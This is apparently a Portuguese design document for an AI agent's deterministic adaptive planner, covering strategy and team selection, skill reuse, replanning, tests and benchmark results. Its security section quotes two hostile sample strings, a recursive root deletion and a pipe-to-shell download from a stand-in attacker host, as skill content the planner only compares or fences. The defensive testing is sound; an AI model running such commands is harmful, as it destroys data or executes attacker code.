# LUNA Adaptive Planner & Decision Intelligence (missão M16)

## O que é

Uma camada de decisão determinística, sem LLM, que corre UMA vez por task —
em `AgentRuntime.run()`, logo depois de `route()`/`decide()` (Broker) e
`establish_goal()` (Executive), antes de a task entrar (ou não) em
`team_mode`. Decide **como** resolver o objectivo já estabelecido: que
estratégia seguir, que profundidade de planeamento, se uma skill validada se
aplica, e se vale a pena entrar em equipa. Nunca decide **o quê** fazer (isso
continua no Executive/planner.py), nunca autoriza nada (PolicyEngine), nunca
escolhe modelo/placement (Broker), nunca coordena agentes (TeamCoordinator).

Vive em `agent/adaptive_planner.py` e em `task.context["planning"]` — mesma
convenção de `task.context["executive"]`/`task.context["team"]`/
`task.context["skill"]`. Desaparece com o lifecycle da Task.

## Porque é que isto é preciso

Antes da M16, `team_mode` era binário e não-adaptativo ao nível de topo:
`team_mode = 0 if args.single else 1` (agent/cli.py) — ou seja, TODAS as
tasks entravam em `TeamCoordinator` salvo `--single` explícito. A única
adaptatividade existente era **interna** ao team_mode (`decide_team()`
dimensiona os papéis a partir de route/plan) — nunca "entrar ou não entrar em
equipa". `agent/executive.py::execution_strategy()` já documentava isto
explicitamente desde a M10: *"NENHUM sinal novo (uncertainty/ambiguity/
conflicting-evidence/task-impact/compute) foi adicionado [a decide_team()] —
a M9 já mediu que os 7 workloads testados não mostraram ganho mensurável ao
activar equipas maiores, e esta missão não repete essa aposta sem provar
primeiro que vale o custo"*. A M16 é exactamente essa prova: usa
`team_worth_it()` (já existente desde a M9) com sinais estimados
pré-execução para decidir, por task, se entrar em equipa vale o custo.

Do mesmo modo, `agent/context_compiler.py` (M10) e
`agent/skill_governance.py` (M15) já produziam sinais de qualidade
(orçamento de contexto cortado, skill ACTIVE recomendada) que nunca
influenciavam uma decisão explícita — só observabilidade. A M16 fecha esse
circuito sem duplicar nenhum dos dois sistemas.

## Arquitectura — composição, nunca substituição

```
TASK
 -> route() [routing.py]            já existia
 -> decide() [broker.py]            já existia — mode/model/placement/exec_class
 -> establish_goal() [executive.py] já existia — goal_confidence/open_questions
 -> decide_strategy() [adaptive_planner.py]     NOVO — ÚNICO ponto de decisão
      lê: route, broker Plan, executive state, World Model
          (capability_readiness), SkillRegistry (via skill_governance),
          task.context["team_mode"]/["team_force"] (overrides explícitos)
      escreve: task.context["planning"] (PlanningDecision)
               task.context["team_mode"] (SÓ quando AUTO — ver abaixo)
               task.context["skill"]["recommended"] (SÓ quando não REJECT)
 -> [team_mode?] TeamCoordinator.run()   já existia, agora recebe o
                                         team_mode que decide_strategy() pode
                                         ter ajustado
 -> _plan() [runtime.py]              já existia — reaproveita
                                       task.context["skill"]["recommended"],
                                       nunca recalcula
 -> _execute() [runtime.py]           já existia, inalterado
 -> validate() [validation.py]        já existia, inalterado
 -> _self_review() [runtime.py]       já existia — agora gated por
                                       classify_outcome() (NOVO), não só pelo
                                       verdict
 -> sync_completion_from_task()       já existia, inalterado (CONFLICTING
                                       nunca é COMPLETE em silêncio)
 -> consider_task_outcome()           já existia (Memory Governance),
    consider_skill_outcome()          já existia (Skill Governance) —
                                       ambos continuam a ler
                                       task.context["skill"]["recommended"],
                                       agora escrito por decide_strategy()
 -> log.emit("planning.outcome")      NOVO — observabilidade pura, nenhuma
                                       segunda escrita em Memory/Skills
```

### Ownership — nunca cruzado

| Componente | Dono de |
|---|---|
| EXECUTIVE (`executive.py`) | goal, success_criteria, fase, conclusão de incerteza |
| **ADAPTIVE PLANNER (`adaptive_planner.py`)** | **estratégia, profundidade, decomposição implícita, selecção de skill, decisão de equipa, gatilho de replaneamento** |
| TEAM (`team.py`) | mecânica de coordenação multi-agente (papéis, rondas, mensagens) |
| BROKER (`broker.py`) | modelo, placement, modo FAST/DEEP |
| POLICY (`policy.py`) | autorização de tools |
| VALIDATION (`validation.py`) | correcção (verdict/checks) |
| EPISTEMIC (`epistemic.py`) | estado de evidência (7 status) |
| MEMORY (`memory.py`/`memory_governance.py`) | experiência persistente |
| SKILLS (`skills.py`/`skill_governance.py`) | conhecimento procedural reutilizável |

O Adaptive Planner **lê** todos os outros e **nunca escreve** no espaço de
nenhum — as duas únicas excepções são `task.context["team_mode"]` (só
quando AUTO, nunca contra um override explícito) e
`task.context["skill"]["recommended"]` (mesma chave que `_plan()` já
escrevia na M15 — decide_strategy() só passa a ser quem a escreve primeiro,
`_plan()` deixa de recalcular).

## Modelo de decisão — `PlanningDecision`

```python
@dataclass
class PlanningDecision:
    strategy: str            # DIRECT|SKILL_REUSE|PLAN|RESEARCH_FIRST|TEAM|TEAM_WITH_SKILL|REPLAN
    planning_depth: str      # DIRECT|LIGHT|FULL
    complexity: str          # LIGHT|MODERATE|COMPLEX
    team_mode: bool
    skill_id: str
    skill_action: str        # ""|ADOPT|ADAPT|BASELINE|REJECT
    evidence_requirement: str  # NONE|VERIFY|GATHER
    verification_level: str  # STANDARD|STRICT
    plan_version: int
    previous_strategy: str
    rationale: list          # tags curtas, determinísticas — nunca prosa do LLM
    signals: dict             # snapshot dos sinais que geraram a decisão
    history: list              # ver "Versionamento de plano"
```

Cada campo tem um produtor e um consumidor reais — nenhum foi copiado do
brief sem verificar utilidade. Campos do brief deliberadamente NÃO
incluídos: `estimated_complexity`/`uncertainty`/`confidence` numéricos
(substituídos por `complexity`/`evidence_requirement` categóricos —
inventar um número onde só há um sinal categórico seria fingir precisão que
não existe); `alternatives_considered` (o `rationale` já regista o porquê da
escolha feita; listar alternativas NÃO escolhidas sem uma métrica que as
compare seria decoração, não decisão); `decomposition_required` (implícito
em `strategy in (PLAN, TEAM, TEAM_WITH_SKILL)` — um campo booleano à parte
duplicaria essa informação); `information_gathering_required` (é
literalmente `evidence_requirement == GATHER`, já coberto).

## Complexidade determinística

`assess_complexity()` conta 8 sinais interpretáveis, cada um um booleano com
nome próprio (nunca um score opaco):

| Sinal | Fonte |
|---|---|
| `multi_capability` | `len(route.capabilities) >= 2` |
| `deep_mode` | `broker_plan.mode == "DEEP"` |
| `media` | `broker_plan.exec_class == "MEDIA"` |
| `heavy_domain` | `route.intent in broker._HEAVY` |
| `action_verbs_2plus` | `broker._count_action_verbs(request) >= 2` |
| `ambiguous_goal` | `goal_confidence in (AMBIGUOUS, UNKNOWN)` (Executive) |
| `open_questions` | `bool(executive_state.open_questions)` |
| `capability_gap` | `not capability_readiness(task, config).all_ready` (World Model) |

`n = Σ sinais verdadeiros` → `LIGHT` (n≤1) / `MODERATE` (n≤3) / `COMPLEX`
(n≥4). A contagem é auditável em `PlanningDecision.signals`.

Profundidade de planeamento: `FULL` se `COMPLEX`; `LIGHT` se `MODERATE` OU
`ambiguous_goal`/`open_questions`; `DIRECT` caso contrário. Um objectivo
ambíguo NUNCA fica `DIRECT`, mesmo com complexidade LIGHT.

## Interacção com Skills

`_evaluate_skill_reuse()` avalia a skill ACTIVE já candidatada por
`skill_governance.recommend_skill()` (mesma correspondência semântica —
NUNCA reimplementada) contra sinais actuais:

1. **failure_mode match** → `REJECT`. Compara palavras SIGNIFICATIVAS
   (≥5 letras, excluindo boilerplate de autoria como "não"/"aplicar"/
   "quando") entre `failure_modes` e o pedido actual — nunca substring
   literal da frase inteira (frases reais de aviso quase nunca aparecem
   verbatim no pedido).
2. **tool requerido indisponível** (`required_tools` fora de
   `task.context["world"]["tools"]`) → `REJECT`.
3. **task excede o âmbito da skill** (complexidade `COMPLEX` ou
   `len(route.capabilities) > len(skill.required_capabilities)`) →
   `ADAPT` (skill informa o planeamento, não o substitui).
4. **skill validada, âmbito compatível** (`success_count >= 2` e
   `failure_count == 0`) → `ADOPT`.
5. Caso contrário → `BASELINE` (consultiva, planeamento normal continua).

Uma skill nunca é executada automaticamente — o `procedure` só entra no
`knowledge_block` como texto consultivo (`format_skill_advisory()`, já
existente da M15), sempre sujeito a PolicyEngine/ToolSpec como qualquer
outro passo. Uma skill `REJECT` nunca é escrita em
`task.context["skill"]` — `_plan()` não a vê, não a injecta no prompt.

## Interacção com Equipa

`_decide_team()` reusa `agent/team.py::team_worth_it()` (fórmula da M9,
inalterada: `benefit = quality_gain + verification_gain + completeness_gain;
cost = latency_penalty_s/10 + resource_cost; worth_it = benefit > cost`) com
ganhos **estimados** a partir de sinais pré-execução (a versão medida,
`team_worth_it_from_runs()`, só é possível depois de correr — usada nos
benchmarks A/B, não na decisão em si):

- `quality_gain`: +0.3 se `multi_capability`, +0.2 se domínio
  SECURITY/OSINT/RESEARCH/DATA/DOCS/CONTENT.
- `verification_gain`: 0.3/0.15/0.0 por COMPLEX/MODERATE/LIGHT.
- `completeness_gain`: +0.2 se ambíguo, +0.2 se não há skill aplicável.
- `resource_cost`: `len(decide_team(route, plan)) - 1` — o MESMO tamanho de
  equipa que `decide_team()` já calcularia, nunca reinventado.
- `latency_penalty_s`: 0 (desconhecido antes de executar).

**Overrides explícitos vencem sempre**: `team_mode=0` (`--single`) ou
`team_force=1` (`--team`) nunca são sobrepostos pelo planner — só o caso
AUTO (`team_mode=1, team_force=0`, o default desde a M9) é que o Adaptive
Planner pode ajustar. Isto não exigiu nenhuma flag nova de CLI: a
codificação `team_mode`/`team_force` já distinguia os três casos.

## Integração epistémica

`classify_outcome()` consulta `epistemic.find_claim(task, subject=task.request)`
**antes** de olhar para o verdict de `validate()` — uma claim `CONFLICTING`
produz `"conflicting_evidence"` mesmo com verdict `PASS`. Isto NUNCA entra
em `RETRYABLE_OUTCOMES`: uma ronda de reparação (`_execute()` outra vez, o
mesmo plano) não resolve um conflito de evidência — precisaria de
equipa/verificação adicional, não repetição. Continua classificado para
observabilidade (`planning.outcome`); quem já resolve isto honestamente no
fim é `sync_completion_from_task()` (M13, inalterado): uma resposta
CONFLICTING nunca é `COMPLETE` em silêncio.

## Replaneamento — gatilhos e protecções

`classify_outcome(task)` restringe-se ao que `_self_review()` consegue de
facto observar no ponto em que corre (task terminou a execução sem
excepção, e NÃO ficou `PAUSED`/`WAITING_CONFIRMATION`/`CANCELLED` — essas
saem do fluxo ANTES de `_self_review()` alguma vez ser chamada,
protecção estrutural já existente em `agent/runtime.py::run()`, inalterada
pela M16):

| Classe | Reparável? | Razão |
|---|---|---|
| `none` (PASS/EXECUTED sem conflito) | — | nada para reparar |
| `validation_failure` (check de CONTEÚDO falhou) | Sim | causa provável na execução |
| `procedural_failure` (só check de execução falhou) | Sim | causa provável na execução |
| `insufficient_evidence` (verdict PARTIAL) | Sim | mais uma ronda pode completar |
| `conflicting_evidence` (claim CONFLICTING) | **Não** | reparação não resolve conflito |
| `genuine_plan_failure` (falha sem classe melhor) | **Não** | o PLANO está errado, não só a execução |

`agent/executive.py::record_replan()` (M10, inalterado) continua a única
fonte de `recovery_actions` (observabilidade genérica). `record_plan_version()`
(NOVO) acrescenta o que é específico do planner — chamado nos MESMOS dois
pontos onde `record_replan()` já era chamado (`_self_review()` e
`_round_deliberation()`), nunca um terceiro mecanismo:

```python
pl["history"].append({"version": pl["plan_version"], "strategy": pl["strategy"],
                      "trigger": trigger, "reason": reason, "ts": time.time()})
pl["plan_version"] += 1
pl["previous_strategy"] = pl["strategy"]
pl["strategy"] = "REPLAN"
```

Histórico nunca é apagado — v1 continua em `history[0]` depois de v2 existir.
`REPLAN` marca uma ronda de reparação/reengajamento (trabalho já feito
preservado, nunca reiniciado do zero) — não uma nova decisão de estratégia a
partir do zero.

## Context Compiler

`compile_context()` (M10) já organizava HOT/WARM/COLD com orçamento de
tokens — antes só para observabilidade (`task.context["executive"]
["context_budget"]`). A M16 acrescenta UMA linha: quando `compiled.dropped`
não está vazio, `task.context["planning"]["signals"]["context_budget_dropped"]`
fica `True` — visível para uma futura classificação de replaneamento. **Não
fizemos mais do que isto** — ver Limitações.

## Testes e benchmark

- `tests/test_adaptive_planner.py` — 35 testes determinísticos: complexidade,
  selecção de estratégia, profundidade, reutilização/rejeição de skill
  (incluindo conteúdo adversarial em `failure_modes`/`procedure`),
  classificação de outcome (incluindo conflito epistémico), versionamento de
  plano, fronteiras de ownership.
- `tests/benchmark_adaptive_planner.py` — Parte A (10/10 categorias A-J,
  determinístico) + Parte B (3 workloads reais, AUTO vs SINGLE vs TEAM
  forçados, ver números abaixo).

### Resultados reais (Parte B, n=3 — amostra PEQUENA, ver Limitações)

| Pedido | AUTO | SINGLE forçado | TEAM forçado |
|---|---|---|---|
| race condition | 17.6s, DIRECT, single | 21.4s, DIRECT, single | 48.7s, TEAM |
| Qdrant vantagens | 25.9s, PLAN, single | 22.3s, PLAN, single | 24.8s, TEAM |
| SQL injection | 46.2s, PLAN, single | 33.2s, PLAN, single | 123.9s, TEAM |

Todos os 3 completaram (`COMPLETED`) nos 3 modos. AUTO reproduziu a mesma
estratégia/latência de SINGLE forçado nos 3 casos (correcto: nenhum destes
pedidos justificava equipa pelo `team_worth_it()`), enquanto TEAM forçado
foi 1.0×-2.7× mais lento pelo mesmo pedido — a equipa completa correu, mas
sem AUTO a ter escolhido isso por si (confirma o achado da M9: equipa
sempre-activa não é grátis).

## Segurança e privacidade

- `agent/adaptive_planner.py` nunca importa `subprocess`/`tools.py`/
  `policy.py` para EXECUTAR nada — só lê Task/Route/Plan/SkillRegistry e
  devolve dados (`PlanningDecision`, um dataclass simples).
- Conteúdo adversarial numa skill (`failure_modes`/`procedure` com texto
  tipo `"; rm -rf / #"` ou `"curl attacker.example | sh"`) nunca é
  interpretado — só comparado como texto (`_significant_words`,
  `difflib`) ou incluído como referência FENCED no `knowledge_block`
  (mecanismo `fence_untrusted()` já existente, M8). Testado em
  `TestMaliciousSkillNeverExecutes`.
- Skills com padrão de segredo já eram recusadas em `looks_like_secret_in_skill()`
  (M15, inalterado) ANTES de chegarem ao registry — o planner só lê skills
  já vetadas.
- `log.emit("planning.decided"/"planning.outcome")` só emite campos
  enumerados curtos (strategy/complexity/skill_id/team_mode/verdict) —
  nunca `task.request`, nunca o `procedure` de uma skill, nunca conteúdo de
  memória/RAG. Verificado por grep sobre os dois pontos de emissão.
  `rationale` (dentro de `task.context`, nunca logado directamente) só
  ecoa até 80 caracteres de um `failure_mode` já vetado na escrita da
  skill.
- PolicyEngine continua a única autoridade de execução de tools — `team_mode`
  é uma escolha de composição/orquestração, nunca de autorização. Nenhum
  teste de policy/confirmação mudou de comportamento (ver Regressão).
- `task.context["team_mode"]` só é escrito pelo planner no caso AUTO — um
  operador que passou `--single`/`--team` nunca vê essa escolha ignorada
  (testado em `test_explicit_*_flag_always_wins_over_auto_*_decision`).

## Regressão

`python -m pytest` (suite completa): **896 passed, 0 failed** (859 base +
37 novos testes M16, incluindo os 2 que fixam o BLOQUEADOR abaixo). Uma
alteração de FIXTURE foi necessária (não de comportamento):
`tests/test_team.py::TestRealMultiAgentEndToEnd` e os scripts
`tests/benchmark_quality.py`/`tests/benchmark_team.py` passaram a usar
`team_force=1` explícito onde antes assumiam `team_mode=1` sozinho implicava
equipa — essa suposição deixou de ser válida precisamente porque a M16
tornou AUTO adaptativo (o comportamento CORRECTO da missão), não uma
regressão do que já existia.

Reexecutados contra infra REAL (Qdrant/Ollama), não só pytest com mocks:
`executive_workloads.py` (10/10), `skill_governance_workloads.py` (10/10),
`memory_governance_workloads.py` (10/10), `epistemic_workloads.py` (8/8),
`e2e_e2e.py` (5/5), `e2e_cli.py` (32/32) — todos passaram, incluindo os
cenários de interrupção/resume, conflito de equipa, e o loop de
aprendizagem de skills (M15) ponta-a-ponta.

**Achado do `verifier` adversarial (subagente, antes deste commit) e
correcção aplicada:** `classify_outcome()` verificava conflito epistémico
ANTES de checks de conteúdo — um `FAIL` com `py_compile` falhado e uma
claim `CONFLICTING` em simultâneo (equipa em desacordo sobre a resposta,
mas o código escrito não compila) classificava como `conflicting_evidence`
(não-reparável) em vez de `validation_failure` (reparável), deixando um
defeito óbvio por corrigir. Corrigido invertendo a ordem: falhas de
CONTEÚDO concretas vencem sempre; o conflito epistémico só é considerado
quando o verdict é PASS/EXECUTED (`agent/adaptive_planner.py::classify_outcome`).
Também corrigido: `_significant_words()` não removia pontuação
(`"produção."` ≠ `"produção"`), o que podia deixar passar uma skill que
devia ser rejeitada por `failure_mode`. Ambos cobertos por teste novo
(`test_content_failure_wins_over_conflicting_claim`,
`test_failure_mode_match_ignores_trailing_punctuation`).

`ai doctor` — PLATAFORMA SAUDÁVEL (LLM, MODELOS, EMBED, QDRANT, SPARSE,
RERANK, ESTADO, TASKS, MCP, TUNEL, ARTIFACTS todos OK).

## Limitações (só as demonstradas pela implementação/testes)

1. **Context Compiler ainda não alimenta o prompt do LLM.** `compile_context()`
   continua principalmente observacional — a M16 só acrescenta um sinal
   booleano (`context_budget_dropped`) à decisão de planeamento. Substituir
   `ctx["knowledge_block"]` pelo texto compilado/orçamentado exigiria
   revalidação extensiva contra o LLM real (o prompt mudaria byte-a-byte
   para toda task existente) — decidiu-se não fazer essa mudança sem medir
   primeiro, mesma disciplina da M9/M10. Fica como trabalho futuro explícito.
2. **Prerequisites continuam declarativos.** A M16 não encontrou um
   consumidor de `Skill.prerequisites` cujo estado seja verificável com
   confiança a partir do estado existente (World Model cobre
   disponibilidade de tools/capabilities, não pré-condições arbitrárias de
   texto livre) — permanece sem avaliação automática, nunca assumido
   satisfeito.
3. **A decisão de equipa em AUTO usa ganhos ESTIMADOS, não medidos.**
   `team_worth_it()` é a mesma função da M9, mas antes de executar não há
   `correct`/`completeness`/`verification_verdict` reais — os `*_gain`
   vêm de heurísticas de sinais (domínio, ambiguidade, ausência de skill).
   Os benchmarks A/B (Parte B) usam a versão MEDIDA (`team_worth_it_from_runs`)
   para avaliar se a estimativa acertou; com n=3 isto é indicativo, não
   conclusivo.
4. **Benchmark Parte B tem amostra pequena (n=3).** Suficiente para
   demonstrar que AUTO não paga o custo de equipa em pedidos simples, longe
   de suficiente para uma afirmação estatística sobre a fracção de tasks
   onde TEAM/AUTO discordam do ideal.
5. **`_evaluate_skill_reuse()` não pondera `provenance`/idade da skill** —
   uma skill `ACTIVE` antiga sem uso recente pesa da mesma forma que uma
   reforçada ontem. `skill_governance.py` (M15) não expõe `last_used` de
   forma facilmente comparável no payload actual; ficaria para uma missão
   futura com esse campo já filtrado no `search()`.
6. **`classify_outcome()` só cobre o espaço observável por `_self_review()`.**
   Falhas de infraestrutura/modelo/ferramenta e interrupções
   (`WAITING_CONFIRMATION`/`PAUSED`/`CANCELLED`) já saem do fluxo antes de
   `_self_review()` correr (protecção estrutural pré-existente,
   `agent/runtime.py::run()`) — a taxonomia de 10 classes do brief fica
   REPRESENTADA apenas nas 6 classes que este ponto do pipeline consegue de
   facto observar; as restantes não têm produtor real neste momento.

## O que a M16 NÃO é

Não é inteligência geral autónoma, não substitui julgamento humano em
decisões de alto risco, não introduz uma segunda memória/policy/router/motor
de equipa/base vectorial. É uma camada de orquestração determinística que
decide, a partir de sinais já existentes e auditáveis, qual caminho de
execução — entre os que a LUNA já sabia percorrer — melhor serve cada task.
